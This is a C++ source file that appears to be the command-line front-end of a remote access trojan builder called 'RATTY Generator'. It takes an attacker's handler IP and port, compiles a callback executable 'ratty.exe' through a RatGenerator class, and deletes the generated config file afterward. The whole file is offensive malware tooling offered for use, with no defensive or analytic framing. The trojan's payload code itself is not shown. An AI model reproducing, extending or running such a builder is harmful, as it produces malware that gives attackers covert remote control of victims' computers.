#include <ratgenerate.hpp>
#include <CLI11.hpp>

int main(int argc, char** argv) {
    CLI::App app{"RATTY Generator (RATTY Executable Generator)"};
    
    std::string LHOST;
    int LPORT;
    
    app.add_option("-l, --lhost", LHOST, "Handler Listening IP")
        ->required();
    app.add_option("-p, --port", LPORT, "Handler Listening Port")
        ->required();
    
    CLI11_PARSE(app, argc, argv);

    bool compiled = RatGenerator::getInstance().Generate(LHOST, LPORT);
    std::system("rm config.hpp"); // clean-up post-compile

    if (compiled) {
        std::cout << "[+] ratty.exe generated successfully!" << std::endl;
    } else {
        std::cout << "[-] Failed to generate ratty.exe!" << std::endl;
    }
}